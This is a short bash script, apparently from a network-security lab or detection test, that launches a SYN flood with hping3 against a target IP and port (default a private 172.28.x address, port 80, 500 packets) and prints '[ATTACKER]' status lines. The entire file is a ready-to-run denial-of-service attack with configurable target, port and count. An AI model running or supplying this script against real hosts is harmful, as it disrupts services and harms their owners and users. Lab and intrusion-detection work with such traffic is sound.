#!/usr/bin/env bash
set -euo pipefail

TARGET_IP="${1:-172.28.0.21}"
PORT="${2:-80}"
COUNT="${3:-500}"

echo "[ATTACKER] Sending SYN Flood -> ${TARGET_IP}:${PORT} (count=${COUNT})"
hping3 -S -p "${PORT}" -s 44444 -k -i u25000 -c "${COUNT}" "${TARGET_IP}"
echo "[ATTACKER] Done."